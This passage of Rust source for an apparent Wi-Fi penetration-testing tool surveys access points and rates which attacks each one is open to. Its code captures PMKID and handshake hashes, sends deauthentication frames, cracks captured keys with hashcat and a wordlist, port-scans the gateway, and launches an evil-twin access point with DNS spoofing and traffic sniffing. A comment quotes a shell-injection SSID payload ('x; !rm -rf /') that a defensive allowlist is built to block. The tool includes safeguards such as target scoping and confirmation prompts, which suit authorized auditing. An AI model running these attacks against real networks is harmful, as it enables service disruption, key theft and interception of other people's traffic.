/// what matters is the ownership and write bits of the resolved chain.
fn check_private_ancestry(p: &Path) -> Result<(), String> {
    let me = uid();
    // NOTE: intentionally STRICTER than check_outdir, which accepts SUDO_UID. This one gates
    // where ROOT creates a work dir; an ancestor owned by the operator (even mode 0755) lets
    // that operator rename the directory out from under a root write - the pre-plant race. So
    // we trust only root or the effective uid here, and make_work prefers /run for exactly
    // this reason. Do NOT add SUDO_UID here to "match" check_outdir - they guard different things.
    // Canonicalize FIRST, then walk. Walking the lexical parents of "/run" goes
    // /run -> / and never inspects /var, which is the real parent of the resolved
    // /var/run - so a writable /var would pass this check while breaking its premise.
    let canon = fs::canonicalize(p).map_err(|e| format!("{}: {e}", p.display()))?;
    let mut cur = Some(canon.as_path());
    while let Some(d) = cur {
        let md = fs::metadata(d).map_err(|e| format!("{}: {e}", d.display()))?;
        if md.mode() & 0o022 != 0 {
            return Err(format!("{} writable beyond its owner (mode {:o})", d.display(), md.mode() & 0o777));
        }
        if md.uid() != 0 && md.uid() != me {
            return Err(format!("{} owned by uid {}", d.display(), md.uid()));
        }
        cur = d.parent();
    }
    Ok(())
}

/// Root's scratch space. /run first: it is root-owned 0755, so the rename race is
/// closed by the filesystem rather than by re-checking. The vetted --out is only used
/// as a fallback, and only when IT is also unwriteable by others - which for a normal
/// `sudo --out /home/kali/captures` it is not, and that is the point.
fn make_work(outdir: &Path) -> Result<PathBuf, String> {
    let mut tried = Vec::new();
    for parent in [PathBuf::from("/run"), outdir.to_path_buf()] {
        if let Err(e) = check_private_ancestry(&parent) {
            tried.push(format!("{}: {e}", parent.display()));
            continue;
        }
        let tmpl = parent.join(".wifi-audit-work.XXXXXXXX");
        let (stdout, stderr) = run("mktemp", &["-d", &tmpl.to_string_lossy()], 0);
        let p = PathBuf::from(stdout.trim());
        if p == parent || !p.starts_with(&parent) {
            tried.push(format!("{}: mktemp unusable ({})", parent.display(), stderr.trim()));
            continue;
        }
        let md = match fs::symlink_metadata(&p) {
            Ok(m) => m,
            Err(e) => { tried.push(format!("{}: {e}", p.display())); continue; }
        };
        if md.file_type().is_symlink() || !md.is_dir() {
            let _ = fs::remove_file(&p);
            tried.push(format!("{}: not a real directory", p.display()));
            continue;
        }
        if md.uid() != uid() || md.mode() & 0o777 != 0o700 {
            let _ = fs::remove_dir_all(&p);
            tried.push(format!("{}: uid {} mode {:o}", p.display(), md.uid(), md.mode() & 0o777));
            continue;
        }
        return Ok(p);
    }
    Err(tried.join(" | "))
}

/// Every exit after `airmon-ng check kill` must go through here, or the guest keeps a
/// dead NetworkManager and loses its lease - the bash version had a trap for this and
/// the first Rust port dropped it, which cost an SSH session.
fn bail(nm_was: bool, work: &Path, code: i32, msg: &str) -> ! {
    eprintln!("{msg}");
    restore_network(nm_was);
    let _ = fs::remove_dir_all(work);
    std::process::exit(code);
}

fn which(p: &str) -> bool {
    Command::new("sh").args(["-c", &format!("command -v {p} >/dev/null 2>&1")]).status().map(|s| s.success()).unwrap_or(false)
}

/// Run a command with stdout/stderr INHERITED so an interactive tool (hashcat's
/// progress bar, airgeddon's TUI) drives the terminal directly. Returns exit code.
fn run_inherit(prog: &str, args: &[&str]) -> i32 {
    Command::new(prog).args(args)
        .stdin(Stdio::inherit()).stdout(Stdio::inherit()).stderr(Stdio::inherit())
        .status().map(|s| s.code().unwrap_or(-1)).unwrap_or(-1)
}

fn base_iface() -> String {
    Command::new("sh").args(["-c", "iw dev | awk '/Interface /{print $2}' | grep -v mon | head -1"]).output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default()
}

/// Newest file in `dir` whose name ends with `suffix`. Hash names are ISO-timestamped,
/// so the lexicographic max is the newest.
fn newest(dir: &Path, suffix: &str) -> Option<PathBuf> {
    let rd = fs::read_dir(dir).ok()?;
    let mut best: Option<(String, PathBuf)> = None;
    for e in rd.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        if name.ends_with(suffix) {
            if best.as_ref().map_or(true, |(b, _)| name.as_str() > b.as_str()) {
                best = Some((name, e.path()));
            }
        }
    }
    best.map(|(_, p)| p)
}

/// Numbered menu over the surveyed BSSs. Returns the chosen BSSID (lowercase, colon form).
/// Accepts a menu number, or a pasted MAC (with or without colons).
fn pick_target(aps: &[Ap]) -> String {
    println!("\n\x1b[1mselect a target\x1b[0m");
    println!("  {:<3} {:<18} {:<3} {:>7}  {:<9} {}", "#", "BSSID", "CH", "SIGNAL", "SEC", "ESSID");
    for (i, a) in aps.iter().enumerate() {
        println!("  {:<3} {:<18} {:<3} {:>5}dBm  {:<9} [{}]",
            i + 1, a.bssid, a.channel,
            a.signal.map(|s| s.to_string()).unwrap_or_else(|| "?".into()),
            if a.privacy.is_empty() || a.privacy == "unknown" { "?" } else { &a.privacy },
            sanitize(&a.essid));
    }
    loop {
        print!("\ntarget [1-{}, or paste a BSSID]: ", aps.len());
        let _ = io::stdout().flush();
        let mut line = String::new();
        // 0 bytes read == EOF (closed stdin / Ctrl-D): return empty so the caller
        // bails. `continue` here spins forever once the pipe closes - the bug the
        // piped smoke test caught.
        if io::stdin().read_line(&mut line).unwrap_or(0) == 0 { return String::new(); }
        let t = line.trim();
        if let Ok(n) = t.parse::<usize>() {
            if n >= 1 && n <= aps.len() {
                println!("selected {n}: {} [{}]", aps[n-1].bssid, sanitize(&aps[n-1].essid));
                return aps[n-1].bssid.clone();
            }
        }
        if let Some(m) = normalize_mac(t) {
            println!("selected by MAC: {m}");
            return m;
        }
        println!("  pick 1-{} or paste a BSSID", aps.len());
    }
}

fn prompt_yn(q: &str) -> bool {
    print!("{q} [y/N] ");
    let _ = io::stdout().flush();
    let mut l = String::new();
    io::stdin().read_line(&mut l).unwrap_or(0);
    matches!(l.trim().to_lowercase().as_str(), "y" | "yes")
}

/// Is this ESSID safe to interpolate into bettercap's `;`-separated eval language?
/// The SSID is air-borne, attacker-chosen bytes: a hostile AP beaconing
/// `x; !rm -rf /` or `x; net.sniff off` would inject commands (bettercap `!` runs
/// a shell). sanitize() only strips control bytes for DISPLAY, so it is NOT enough
/// here. Allowlist instead: non-empty, <=32, and only [A-Za-z0-9 _.-]. Anything else
/// must not reach the eval sink.
fn safe_essid_for_eval(s: &str) -> bool {
    !s.is_empty() && s.len() <= 32
        && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | '_' | '-' | '.'))
}

// ----------------------------------------------------------------- config

#[derive(Default, Clone)]
struct Cfg {
    ssid: String,
    bssid: String,
    chan: u32,
    secs: u64,
    out: PathBuf,
    mon: String,
    keep_raw: bool,
    parse_csv: PathBuf,
    auto: String,
    wordlist: String,
    json: bool,
    // Regulatory country for the native backend, from $WIFI_AUDIT_COUNTRY. NOT a flag: the GUI is
    // the primary caller and it configures the child through the environment, the same way it pipes
    // the picked station on stdin. Empty means do not pass -C at all, so channels 12/13 stay
    // passive-only - which is a different thing from passing a wrong code.
    country: String,
}

fn value_at(args: &[String], at: usize, k: &str) -> Result<String, String> {
    args.get(at + 1).cloned().ok_or_else(|| format!("{k} needs a value"))
}

fn parse_args() -> Result<Cfg, String> {
    let mut c = Cfg { chan: 1, secs: 35, out: PathBuf::new(), ..Default::default() };
    let args: Vec<String> = env::args().skip(1).collect();
    let mut i = 0usize;
    while i < args.len() {
        let a = args[i].clone();
        i += 1;
        match a.as_str() {
            // value flags consume one more element; no closure, which would borrow i
            "--ssid" => { c.ssid = value_at(&args, i - 1, "--ssid")?; i += 1; }
            "--bssid" => { c.bssid = value_at(&args, i - 1, "--bssid")?; i += 1; }
            "--chan" => { c.chan = value_at(&args, i - 1, "--chan")?.parse().map_err(|_| "bad --chan".to_string())?; i += 1; }
            "--seconds" => { c.secs = value_at(&args, i - 1, "--seconds")?.parse().map_err(|_| "bad --seconds".to_string())?; i += 1; }
            "--out" => { c.out = PathBuf::from(value_at(&args, i - 1, "--out")?); i += 1; }
            "--iface" => { c.mon = value_at(&args, i - 1, "--iface")?; i += 1; }
            "--parse-csv" => { c.parse_csv = PathBuf::from(value_at(&args, i - 1, "--parse-csv")?); i += 1; }
            "--auto" => { c.auto = value_at(&args, i - 1, "--auto")?; i += 1; }
            "--wordlist" => { c.wordlist = value_at(&args, i - 1, "--wordlist")?; i += 1; }
            "--json" => c.json = true,
            "--keep-raw" => c.keep_raw = true,
            "-h" | "--help" => { print!("{HELP}"); std::process::exit(0); }
            other => return Err(format!("unknown arg: {other}")),
        }
    }
    if c.out.as_os_str().is_empty() {
        c.out = default_out();
    }
    // Country comes from the environment, not argv. A typo here is refused loudly and then dropped
    // rather than passed through: a garbage code to uwifi can silently restrict which channels the
    // radio is allowed to use, and a survey that quietly skips the target channel looks identical to
    // "nobody is home".
    c.country = env::var("WIFI_AUDIT_COUNTRY").unwrap_or_default().trim().to_ascii_uppercase();
    if !c.country.is_empty()
        && (c.country.len() != 2 || !c.country.chars().all(|ch| ch.is_ascii_alphabetic()))
    {
        eprintln!("[WARN] ignoring WIFI_AUDIT_COUNTRY='{}' (needs a two-letter code like PL)", c.country);
        c.country = String::new();
    }
    if !c.bssid.is_empty() {
        c.bssid = normalize_mac(&c.bssid).ok_or_else(|| format!("--bssid must be aa:bb:cc:dd:ee:ff or aabbccddeeff, got '{}'", c.bssid))?;
    }
    Ok(c)
}

const HELP: &str = "\
wifi-audit - recon, feasibility verdict, then a menu of what actually applies

  sudo wifi-audit --ssid LAB_WIFI_ROUTER_2.4
  sudo wifi-audit --bssid 02:00:5E:10:00:A1 --chan 1 --seconds 40
  wifi-audit --parse-csv survey-01.csv --ssid LAB_WIFI_ROUTER_2.4   # offline, no radio

  --ssid ESSid      target by name (exact; ambiguous matches abort)
  --bssid MAC       target by MAC - preferred, it cannot be ambiguous
  --chan N          2.4 GHz channel to lock (default 1)
  --iface NAME      monitor interface to use (default: create one)
  --seconds N       survey window (default 35)
  --out DIR         where scoped hashes go (default ~/captures); vetted, 0600
  --keep-raw        also keep the CHANNEL-WIDE pcap (contains neighbours' frames)
  --auto N          run menu item N and exit
  --json            print the survey as JSON and exit (for the GUI; works with --parse-csv)
  --wordlist FILE   wordlist for the dictionary attack (action 3);
                    default: /usr/share/wordlists/rockyou.txt
  --parse-csv FILE  resolve a target from a saved survey: no radio, no root

  ENVIRONMENT (not flags - the GUI configures the child this way)
  WIFI_AUDIT_BACKEND  guest | native. Default is auto: native on macOS when uwifi and its
                      firmware are found, otherwise the Linux guest path.
  WIFI_AUDIT_COUNTRY  two-letter regulatory code for the native backend, e.g. PL. Unset means
                      no -C is passed, leaving channels 12/13 passive-only.
  UWIFI_BIN, UWIFI_FW_DIR  override where the userspace driver and MT7662 firmware live.

  On the native backend menu 2 reads the station to unicast-deauth from STDIN, the same contract
  the guest path already uses. Blank (or closed stdin) deauths the first station observed on the
  target; a group address is refused, and PMKID (menu 1) is guest-only.

  With neither --ssid nor --bssid, the tool surveys and then shows a numbered
  menu of every BSS in range so you pick the target interactively.
";

// ----------------------------------------------------------------- verdict

#[derive(Clone, Copy, PartialEq, Debug)]
enum State { Yes, No, Unknown }

impl State {
    fn label(self) -> &'static str {
        match self {
            State::Yes => "yes",
            State::No => "no",
            State::Unknown => "UNVERIFIED",
        }
    }
}

struct Verdict { name: &'static str, state: State, why: String }

/// Three states, because two were not enough. The first draft wrote
/// `ok: ap.akm != "SAE"`, so an EMPTY akm - no row, a rejected row, an unrecognised
/// column - produced "yes": absence of evidence became permission to attack. Unknown
/// is now its own state and the verdicts that depend on it refuse to guess.
/// `akm_note` carries the reason a posture is UNVERIFIED (single-frame conflict, failed
/// decoder, column/IE disagreement). When present, BOTH AKM-gated verdicts are forced closed:
/// an unauthenticated, air-borne input that we could not confirm must never authorise an
/// attack - the exact fail-open class this whole file has been eliminating.
fn build_verdict(wps: &str, mfpr: &str, akm: Akm, akm_note: Option<&str>) -> Vec<Verdict> {
    let mut v = Vec::new();
    let unverified = akm_note.map(|s| s.to_string());
    v.push(Verdict {
        name: "PMKID capture (no deauth)",
        state: if unverified.is_some() {
            State::Unknown
        } else {
            match akm {
                Akm::PsK | Akm::Transition => State::Yes,
                Akm::Sae | Akm::Eap | Akm::Open => State::No,
                Akm::Unknown => State::Unknown,
            }
        },
        why: match &unverified {
            Some(n) => n.clone(),
            None => match akm {
                Akm::PsK => "WPA2-PSK: PMKID may be offered; M12E2 pairs are captured either way".into(),
                Akm::Transition => "WPA2/WPA3 transition: the PSK half still carries PMKID".into(),
                Akm::Sae => "WPA3-SAE only: no PMKID in the handshake, offline capture impossible".into(),
                Akm::Eap => "802.1X/enterprise: there is no shared PSK to recover this way".into(),
                Akm::Open => "open network: nothing to crack".into(),
                Akm::Unknown => "AKM unverified - not offering an attack on the assumption that this is WPA2".into(),
            },
        },
    });
    // Transition mode is its own finding: SAE is offered, so the AP is WPA3-capable, but the
    // WPA2 fallback being live is what makes it downgradeable by a rogue and offline-crackable.
    // A pure-WPA3 AP scores No here, which is the whole point of running WPA3-only.
    v.push(Verdict {
        name: "WPA3 downgrade / transition exposed",
        state: if unverified.is_some() {
            State::Unknown
        } else {
            match akm {
                Akm::Transition => State::Yes,
                Akm::Sae | Akm::PsK | Akm::Eap | Akm::Open => State::No,
                Akm::Unknown => State::Unknown,
            }
        },
        why: match &unverified {
            Some(n) => n.clone(),
            None => match akm {
                Akm::Transition => "PSK+SAE advertised together: a rogue AP can force the WPA2 path".into(),
                Akm::Sae => "SAE only: no WPA2 fallback offered - WPA3-only is doing its job".into(),
                Akm::PsK => "no WPA3 offered, so nothing to downgrade from".into(),
                Akm::Eap => "enterprise: not a PSK network".into(),
                Akm::Open => "open network".into(),
                Akm::Unknown => "AKM unverified".into(),
            },
        },
    });
    v.push(Verdict {
        name: "Handshake via unicast deauth",
        state: match mfpr {
            "yes" => State::No,
            "no" => State::Yes,
            _ => State::Unknown,
        },
        why: match mfpr {
            "yes" => "PMF is REQUIRED - unauthenticated deauth frames will be dropped".into(),
            "no" => "PMF not required by this AP".into(),
            _ => "PMF unverified (no tshark, or no RSN IE captured) - may still work".into(),
        },
    });
    v.push(Verdict { name: "Offline dictionary crack", state: State::Yes, why: "offline dictionary against captured digests".into() });
    v.push(Verdict {
        name: "WPS PIN / Pixie Dust",
        state: match wps { "yes" => State::Yes, "no" => State::No, _ => State::Unknown },
        why: match wps {
            "yes" => "WPS advertised - check lockout behaviour first".into(),
            "no" => "AP does not advertise WPS - PIN brute and Pixie Dust are both unavailable".into(),
            _ => "WPS state unknown (apt install reaver to check)".into(),
        },
    });
    v.push(Verdict { name: "Gateway surface (admin/UPnP)", state: State::Yes, why: "gateway reachable through the guest's NAT uplink".into() });
    v.push(Verdict { name: "Evil twin / captive portal", state: State::Yes, why: "constructible; it will steal this Mac's own association".into() });
    v
}

/// RSN capability bits, as 802.11 defines them and as tshark decodes them:
///   bit 6 (0x40) = Management Frame Protection REQUIRED
///   bit 7 (0x80) = Management Frame Protection CAPABLE
/// Returns (capable, required). Swapping these is not cosmetic: it turns a
/// capable-but-not-required AP into a "deauth is impossible" verdict, which is exactly
/// what the first draft reported for RSN cap 0x008c on this very network.
pub fn pmf_from_rsn_cap(v: u32) -> (bool, bool) {
    (v & 0x80 != 0, v & 0x40 != 0)
}

fn print_verdict(v: &[Verdict]) {
    println!("\n  {:<3} {:<34} {:<10} {}", "#", "ATTACK CLASS", "VERDICT", "WHY");
    println!("  {:<3} {:<34} {:<10} {}", "-", "----------------------------------", "--------", "----");
    for (i, x) in v.iter().enumerate() {
        println!("  {:<3} {:<34} {:<10} {}", i + 1, x.name, x.state.label(), x.why);
    }
    println!("\n       excluded by what the AP advertises, not by tool availability.");
}

// ----------------------------------------------------------------- actions

fn capture_hashes(cfg: &Cfg, mon: &str, target: &str, work: &Path, tag: &str, secs: u64) -> io::Result<()> {
    verify_work_dir(work).map_err(|e| io::Error::other(e))?;
    let raw = work.join(format!("{tag}.pcapng"));
    let _ = fs::remove_file(&raw); // hcxdumptool refuses to overwrite
    let (out, err) = run("hcxdumptool", &["-i", mon, &format!("-c{}a", cfg.chan), "-w", raw.to_str().unwrap(), "--rds=2", "-t", "4"], secs);
    if !raw.exists() {
        println!("       hcxdumptool produced no capture");
        println!("       {}", err.lines().next().unwrap_or(""));
        return Ok(());
    }
    let all_path = work.join(format!("{tag}.all"));
    let _ = fs::remove_file(&all_path); // hcxpcapngtool overwrites; never through a leftover link
    let _ = run("hcxpcapngtool", &["-o", all_path.to_str().unwrap(), raw.to_str().unwrap()], 0);
    let all = fs::read_to_string(&all_path).unwrap_or_default();
    let scoped = scope_22000(&all, target);
    let total = all.lines().filter(|l| l.starts_with("WPA*")).count();
    println!("  digests for the pinned target: {} (of {total} captured; {} discarded as other BSSIDs)",
             scoped.len(), total.saturating_sub(scoped.len()));
    if scoped.is_empty() {
        println!("       nothing scoped to {target} - the AP may not emit PMKID; try menu 2");
        return Ok(());
    }
    let stamp = run("date", &["-u", "+%Y%m%dT%H%M%SZ"], 0).0.trim().to_string();
    let dest = cfg.out.join(format!("hash.{stamp}.{tag}.22000"));
    write_secure(&dest, format!("{}\n", scoped.join("\n")).as_bytes())?;
    println!("       wrote {} (0600)", dest.display());
    if cfg.keep_raw {
        println!("  [WARN] --keep-raw: {} is CHANNEL-WIDE (neighbours' frames)", raw.display());
        let d = cfg.out.join(format!("pmkid-channel.{stamp}.pcapng"));
        let data = fs::read(&raw)?;
        write_secure(&d, &data)?;
        println!("       wrote {}", d.display());
    } else {
        println!("       raw channel-wide pcap stays in the temp dir");
    }
    let _ = out;
    Ok(())
}

fn action_deauth(cfg: &Cfg, mon: &str, target: &str, clients: &[String], work: &Path) -> io::Result<()> {
    println!("Clients seen for {target}:");
    for c in clients.iter().take(8) {
        println!("       {c}");
    }
    print!("Unicast client MAC (blank = BROADCAST, which drops every client INCLUDING THIS MAC): ");
    let _ = io::stdout().flush();
    let mut cl = String::new();
    io::stdin().read_line(&mut cl)?;
    let cl = cl.trim().to_string();
    if cl.is_empty() {
        print!("BROADCAST deauth affects your own connection and every device. Type YES to proceed: ");
        let _ = io::stdout().flush();
        let mut a = String::new();
        io::stdin().read_line(&mut a)?;
        if a.trim() != "YES" {
            println!("aborted");
            return Ok(());
        }
        let _ = run("aireplay-ng", &["-0", "8", "-a", target, mon], 45);
    } else {
        let cl = normalize_mac(&cl).map(|m| m.to_string()).unwrap_or(cl.clone());
        println!("aireplay-ng -0 4 -a {target} -c {cl} {mon}");
        let _ = run("aireplay-ng", &["-0", "4", "-a", target, "-c", &cl, mon], 60);
    }
    println!("capturing the reconnect passively...");
    capture_hashes(cfg, mon, target, work, "handshake", 60)
}

fn action_crack(cfg: &Cfg, target: &str) {
    let hash = match newest(&cfg.out, "22000") {
        Some(h) => h,
        None => { println!("no .22000 in {} - run PMKID (1) or handshake (2) first", cfg.out.display()); return; }
    };
    // scope to target via the shared helper (field 3 of a 22000 line = AP MAC, colonless)
    let lines = fs::read_to_string(&hash).unwrap_or_default();
    let scoped = scope_22000(&lines, target);
    if scoped.is_empty() {
        println!("no hashes for {target} in {} (it may be unscoped or the target differs)", hash.display());
        return;
    }
    let out = cfg.out.join("hash.scope.22000");
    if let Err(e) = write_secure(&out, scoped.join("\n").as_bytes()) { println!("cannot write scoped hash: {e}"); return; }
    println!("{} target hash(es) scoped -> {}", scoped.len(), out.display());

    let wl = if !cfg.wordlist.is_empty() { cfg.wordlist.clone() }
        else if Path::new("/usr/share/wordlists/rockyou.txt").exists() { "/usr/share/wordlists/rockyou.txt".into() }
        else { println!("no wordlist found - pass --wordlist FILE"); return; };
    if !which("hashcat") { println!("hashcat not installed in guest (apt install hashcat)"); return; }

    println!("note: guest hashcat is CPU-only (no GPU passthrough into the VM).");
    println!("      for a hard key, scp hash.scope.22000 to the 4090 host instead.");
    println!("running: hashcat -m 22000 -a 0 {} {}", out.display(), wl);
    let code = run_inherit("hashcat", &["-m", "22000", "-a", "0", out.to_str().unwrap(), &wl]);
    println!("hashcat exited {code}  (0 = cracked, 1 = exhausted / no result)");
}

fn ip() -> Option<String> {
    let o = Command::new("sh").args(["-c", "ip -4 addr show dev eth0 2>/dev/null | awk '/inet /{print $2}' | cut -d/ -f1 | head -1"]).output().ok()?;
    Some(String::from_utf8_lossy(&o.stdout).trim().to_string())
}

fn action_gateway() {
    if let Some(me) = ip() {
        println!("guest IP on the NAT: {me}  (what the router sees this VM as)");
    }
    let gw = Command::new("sh").args(["-c", "ip route 2>/dev/null | awk '/default/{print $3; exit}'"]).output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
    let gw = if gw.is_empty() { "192.168.1.1".to_string() } else { gw };
    println!("Gateway from the guest's view: {gw} (NAT - the router sees this as the Mac's address)");
    let (o, _) = run("nmap", &["-Pn", "-sT", "-p", "21,22,23,53,80,443,445,1900,7547,8080,8443", "--open", &gw], 120);
    for l in o.lines().filter(|l| l.contains("/tcp") || l.contains("Nmap done")) {
        println!("       {l}");
    }
    let (o, _) = run("curl", &["-s", "-m", "8", "-D", "-", "-o", "/dev/null", &format!("http://{gw}/")], 0);
    for l in o.lines().filter(|l| l.starts_with("HTTP/") || l.to_lowercase().starts_with("server")) {
        println!("       {l}");
    }
    let o = Command::new("sh").args(["-c", &format!("echo | openssl s_client -connect {gw}:443 2>/dev/null | openssl x509 -noout -subject -issuer 2>/dev/null")])
        .output().map(|x| String::from_utf8_lossy(&x.stdout).into_owned()).unwrap_or_default();
    for l in o.lines() {
        println!("       {l}");
    }
}

fn action_twin(cfg: &Cfg, mon: &str, ap_essid: &str) {
    let base = base_iface();
    println!("Evil twin makes this Mac roam onto a network YOU control.");
    println!("SINGLE RADIO: hosting the rogue AP reconfigures {base} out of monitor mode -");
    println!("  this capture session ENDS. The rogue's internet backhaul rides the host's");
    println!("  built-in WiFi via NAT (the guest uplink), so a captive portal can serve.");
    println!("  SSID to clone: [{ap_essid}]");
    if !which("bettercap") && !which("airgeddon") {
        println!("apt install bettercap hostapd dnsmasq   (or: apt install airgeddon)");
        return;
    }
    if !prompt_yn("launch rogue now? this tears down the monitor iface") { println!("aborted"); return; }
    let _ = run("airmon-ng", &["stop", mon], 0);
    if which("airgeddon") {
        println!("starting airgeddon (interactive): pick evil twin / AP clone");
        run_inherit("airgeddon", &[]);
    } else if !safe_essid_for_eval(ap_essid) {
        // The SSID is air-borne attacker bytes. bettercap's eval language separates
        // commands with ';' and runs shell via '!', so an AP beaconing
        // `x; !rm -rf /` would inject. Refuse the string-interpolation path.
        println!("  [REFUSED] SSID [{ap_essid}] contains bytes that are not safe to pass");
        println!("            into bettercap's eval language (allowlist: A-Za-z0-9 _.- , <=32).");
        println!("            Use the interactive airgeddon path, or set the SSID by hand.");
    } else {
        println!("best-effort bettercap evil twin - VERIFY module names for your bettercap version");
        let eval = format!("wifi.recon on; ap.evil on; ap.evil.ssid {ap_essid}; ap.evil.channel {}; http.proxy.on; dns.spoof.on; net.sniff on", cfg.chan);
        run_inherit("bettercap", &["-iface", &base, "-no-restport", "-eval", &eval]);
    }
    println!("to resume capture, re-run the tool (it recreates the monitor iface).");
}

// ----------------------------------------------------------------- main

// benign: nm_was / mfpc carry an initial value that the live branch overwrites before
// the offline branch ever reads it. Rewiring that control flow to silence the lint is
// how the last few bugs got introduced, so it is allowed rather than "fixed".
#[allow(unused_assignments)]
fn main() {
    let cfg = match parse_args() {
        Ok(c) => c,
        Err(e) => { eprintln!("{e}\n(for usage: wifi-audit --help)"); std::process::exit(2); }
    };

    // ---- offline mode: resolve a target from a saved survey. No radio, no root.
    if !cfg.parse_csv.as_os_str().is_empty() {
        let text = match fs::read_to_string(&cfg.parse_csv) {
            Ok(t) => t,
            Err(e) => { eprintln!("cannot read {}: {e}", cfg.parse_csv.display()); std::process::exit(2); }
        };
        let (aps, stas) = parse_airodump_csv(&text);
        if cfg.json { println!("{}", aps_to_json(&aps, &stas)); std::process::exit(0); }
        if !cfg.bssid.is_empty() {
            println!("pinned: {}", cfg.bssid);
            std::process::exit(0);
        }
        if cfg.ssid.is_empty() {
            eprintln!("give --ssid or --bssid");
            std::process::exit(2);
        }
        match resolve(&aps, &cfg.ssid) {
            Resolution::Unique(b) => { println!("RESOLVED {} -> {b}", sanitize(&cfg.ssid)); std::process::exit(0); }
            Resolution::None => {
                println!("NO EXACT MATCH for '{}'. Names seen:", sanitize(&cfg.ssid));
                for a in &aps { println!("  {}  [{}]", a.bssid, sanitize(&a.essid)); }
                std::process::exit(1);
            }
            Resolution::Multiple(_) => std::process::exit(1),
        }
    }

    // ---- backend selection. Native needs NO root, so this branch must sit ABOVE the uid()
    // check below, not after it: putting it lower is the mistake that would make the rootless
    // path unreachable and re-create the "run as root" demand for a USB card that works fine as
    // an ordinary user.
    // No --backend flag: the tool decides. Native where it can actually run (macOS plus a
    // discoverable uwifi plus its firmware), otherwise the Linux path exactly as before.
    // $WIFI_AUDIT_BACKEND=guest|native overrides, for when the auto-rule's premises are unusual -
    // e.g. forcing the guest path on a Mac that has both available.
    let auto_native = env::consts::OS == "macos" && native::discover().is_ok();
    let want_native = match env::var("WIFI_AUDIT_BACKEND").unwrap_or_default().as_str() {
        "guest" => false,
        "native" => true,
        _ => auto_native,
    };
    if want_native && env::consts::OS != "macos" {
        eprintln!("the native backend is macOS-only (uwifi over libusb); use the guest path here");
        std::process::exit(2);
    }
    // Create the capture directory BEFORE either backend runs. It used to happen only on the Linux
    // path, below the native dispatch, so the rootless path refused its own default with
    // "refusing --out: '…' is not a directory" and the GUI's first survey could not even start.
    if let Err(e) = ensure_out(&cfg.out) {
        eprintln!("refusing --out: {e}");
        eprintln!("  the default is {}; pass --out DIR to choose another", default_out().display());
        std::process::exit(1);
    }
    if want_native {
        std::process::exit(native::run(&cfg));
    }

    if uid() != 0 { eprintln!("run as root (needs monitor mode + injection)"); std::process::exit(1); }
    for t in ["airodump-ng", "aireplay-ng", "hcxdumptool", "hcxpcapngtool"] {
        if !which(t) { eprintln!("missing: {t}  (apt install aircrack-ng hcxdumptool hcxtools)"); std::process::exit(1); }
    }
    let outdir = match check_outdir(&cfg.out) {
        Ok(d) => d,
        Err(e) => { eprintln!("refusing --out: {e}"); eprintln!("  try the default: {}", default_out().display()); std::process::exit(1); }
    };
    let mut cfg = cfg;
    cfg.out = outdir;
    let mut nm_was = false;
    let work = match make_work(&cfg.out) {
        Ok(w) => w,
        Err(e) => { eprintln!("cannot create a private work dir: {e}"); std::process::exit(1); }
    };

    println!("\n\x1b[1m1. radio\x1b[0m");
    // .output(), not .status(): status() inherits stdout, so pgrep printed its own PID
    // into the middle of the tool's report.
    nm_was = Command::new("pgrep").args(["-x", "NetworkManager"]).output().map(|o| o.status.success()).unwrap_or(false);
    let _ = run("airmon-ng", &["check", "kill"], 0);
    let mon = if !cfg.mon.is_empty() {
        cfg.mon.clone()
    } else {
        let existing = Command::new("sh").args(["-c", "iw dev | awk '/Interface /{print $2}' | grep mon | head -1"]).output()
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
        if !existing.is_empty() { existing } else {
            let base = Command::new("sh").args(["-c", "iw dev | awk '/Interface /{print $2; exit}'"]).output()
                .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
            if base.is_empty() {
                bail(nm_was, &work, 1, "no wireless interface - is the USB device attached to the VM?");
            }
            let _ = run("airmon-ng", &["start", &base], 0);
            Command::new("sh").args(["-c", "iw dev | awk '/Interface /{print $2}' | grep mon | head -1"]).output()
                .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default()
        }
    };
    if mon.is_empty() || !Path::new(&format!("/sys/class/net/{mon}")).exists() {
        bail(nm_was, &work, 1, "could not get a monitor interface");
    }
    let _ = run("ip", &["link", "set", &mon, "up"], 0);
    let _ = run("iw", &["dev", &mon, "set", "freq", &format!("{}", 2407 + 5 * cfg.chan)], 0);
    println!("monitor iface: {mon}   locked to 2.4 GHz ch {}", cfg.chan);

    println!("\n\x1b[1m2. passive survey ({}s, no frames transmitted)\x1b[0m", cfg.secs);
    let base = work.join("survey").to_str().unwrap().to_string();
    if let Err(e) = survey(&mon, cfg.secs, "bg", &base) {
        bail(nm_was, &work, 1, &format!("survey failed: {e}"));
    }
    let csv = work.join("survey-01.csv");
    if !csv.exists() {
        bail(nm_was, &work, 1, "airodump produced no CSV");
    }
    // Read BYTES then lossy-decode the whole file: read_to_string would Err on the first
    // invalid-UTF-8 byte, so a single hostile row could blank the entire survey, and
    // unwrap_or_default() turned that into an empty scan reported as success (exit 0).
    // This matches parse_ap_row's per-field lossy design and never exits 0 on a real error.
    let csv_bytes = match fs::read(&csv) {
        Ok(b) => b,
        Err(e) => bail(nm_was, &work, 1, &format!("cannot read survey CSV: {e}")),
    };
    let csv_text = String::from_utf8_lossy(&csv_bytes).into_owned();
    let (aps, stas) = parse_airodump_csv(&csv_text);
    println!("       {} BSSs in range", aps.len());
    // machine mode: emit the survey as JSON and leave cleanly. The radio was opened, so the
    // exit path must still restore NetworkManager (the lease) and drop the temp work dir.
    if cfg.json {
        println!("{}", aps_to_json(&aps, &stas));
        restore_network(nm_was);
        let _ = fs::remove_dir_all(&work);
        std::process::exit(0);
    }

    println!("\n\x1b[1m3. target\x1b[0m");
    let target = if !cfg.bssid.is_empty() {
        if !aps.iter().any(|a| a.bssid == cfg.bssid) { println!("pinned BSSID not seen in this survey; proceeding on your word"); }
        println!("pinned by --bssid: {}", cfg.bssid);
        cfg.bssid.clone()
    } else if !cfg.ssid.is_empty() {
        match resolve(&aps, &cfg.ssid) {
            Resolution::Unique(b) => { println!("resolved '{}' -> {b}", cfg.ssid); b }
            Resolution::None => {
                println!("No AP with ESSID exactly '{}' in this survey. Names seen:", sanitize(&cfg.ssid));
